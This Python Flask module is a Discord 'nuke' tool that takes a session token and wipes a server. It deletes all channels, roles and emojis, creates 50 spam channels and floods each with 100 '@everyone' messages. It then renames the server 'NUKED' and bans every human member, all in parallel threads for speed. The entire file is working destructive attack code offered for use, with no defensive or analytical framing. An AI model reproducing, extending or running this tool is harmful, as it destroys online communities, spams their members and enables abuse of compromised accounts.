"""
NUKE module — Full server destruction sequence
Order: delete channels → delete roles → delete emojis → spam channels → spam msgs → rename → ban all
Everything runs with parallel threads for maximum speed
"""
import asyncio
import aiohttp
from flask import Blueprint, request, jsonify, session
from .base import DiscordClient

nuke_bp = Blueprint('nuke', __name__)


def _get_creds():
    return session.get('token'), session.get('guild_id')


async def _full_nuke(token: str, guild_id: str, nuke_msg: str):
    client  = DiscordClient(token)
    report  = {}

    async with aiohttp.ClientSession() as sess:

        # ── 1. DELETE ALL CHANNELS ──────────────────────────────────────
        _, channels = await client.get(sess, f'/guilds/{guild_id}/channels')
        channels    = channels if isinstance(channels, list) else []

        async def del_ch(s, ch):
            st, _ = await client.delete(s, f'/channels/{ch["id"]}')
            return st in (200, 204), ch.get('name', ch['id'])

        r = await client.parallel(channels, del_ch, threads=8)
        report['channels_deleted'] = sum(1 for x in r if x['ok'])

        # ── 2. DELETE ALL ROLES ─────────────────────────────────────────
        _, roles  = await client.get(sess, f'/guilds/{guild_id}/roles')
        roles     = [r for r in (roles or []) if not r.get('managed') and r.get('name') != '@everyone']

        async def del_role(s, role):
            st, _ = await client.delete(s, f'/guilds/{guild_id}/roles/{role["id"]}')
            return st in (200, 204), role.get('name', role['id'])

        r = await client.parallel(roles, del_role, threads=6)
        report['roles_deleted'] = sum(1 for x in r if x['ok'])

        # ── 3. DELETE ALL EMOJIS ────────────────────────────────────────
        _, emojis = await client.get(sess, f'/guilds/{guild_id}/emojis')
        emojis    = emojis if isinstance(emojis, list) else []

        async def del_emoji(s, e):
            st, _ = await client.delete(s, f'/guilds/{guild_id}/emojis/{e["id"]}')
            return st in (200, 204), e.get('name', e['id'])

        r = await client.parallel(emojis, del_emoji, threads=4)
        report['emojis_deleted'] = sum(1 for x in r if x['ok'])

        # ── 4. CREATE 50 SPAM CHANNELS ──────────────────────────────────
        spam_chs = []

        async def create_nuke_ch(s, i):
            st, data = await client.post(s, f'/guilds/{guild_id}/channels', json={
                'name': f'💀nuked-{i+1}',
                'type': 0,
            })
            if st in (200, 201):
                spam_chs.append(data)
            return st in (200, 201), f'nuked-{i+1}'

        await client.parallel(list(range(50)), create_nuke_ch, threads=8)
        report['spam_channels'] = len(spam_chs)

        # ── 5. SPAM 100 MSGS IN EACH CHANNEL ───────────────────────────
        total_msgs = 0
        ch_idx     = 0
        lock       = asyncio.Lock()

        async def spam_worker(s):
            nonlocal ch_idx, total_msgs
            while True:
                async with lock:
                    if ch_idx >= len(spam_chs):
                        return
                    ch = spam_chs[ch_idx]
                    ch_idx += 1
                for _ in range(100):
                    st, _ = await client.post(s, f'/channels/{ch["id"]}/messages', json={'content': nuke_msg})
                    if st in (200, 201):
                        async with lock:
                            total_msgs += 1

        await asyncio.gather(*[spam_worker(sess) for _ in range(8)])
        report['messages_sent'] = total_msgs

        # ── 6. RENAME SERVER ────────────────────────────────────────────
        st, _ = await client.patch(sess, f'/guilds/{guild_id}', json={'name': '💀 NUKED 💀'})
        report['renamed'] = st in (200, 204)

        # ── 7. BAN ALL MEMBERS ──────────────────────────────────────────
        members = []
        after   = '0'
        while True:
            st, batch = await client.get(sess, f'/guilds/{guild_id}/members?limit=1000&after={after}')
            if st != 200 or not batch:
                break
            members.extend([m for m in batch if not m['user'].get('bot')])
            if len(batch) < 1000:
                break
            after = batch[-1]['user']['id']

        async def do_ban(s, m):
            st, _ = await client.put(s, f'/guilds/{guild_id}/bans/{m["user"]["id"]}', json={'delete_message_seconds': 0})
            return st in (200, 204), m['user'].get('username', '')

        r = await client.parallel(members, do_ban, threads=5)
        report['members_banned'] = sum(1 for x in r if x['ok'])

    return {'ok': True, 'report': report}


@nuke_bp.route('/full', methods=['POST'])
def full_nuke():
    token, guild_id = _get_creds()
    if not token:
        return jsonify({'ok': False, 'error': 'Not connected'}), 401

    data     = request.get_json() or {}
    nuke_msg = data.get('message', '@everyone 💀 THIS SERVER HAS BEEN NUKED 💀')

    return jsonify(DiscordClient.run(_full_nuke(token, guild_id, nuke_msg)))
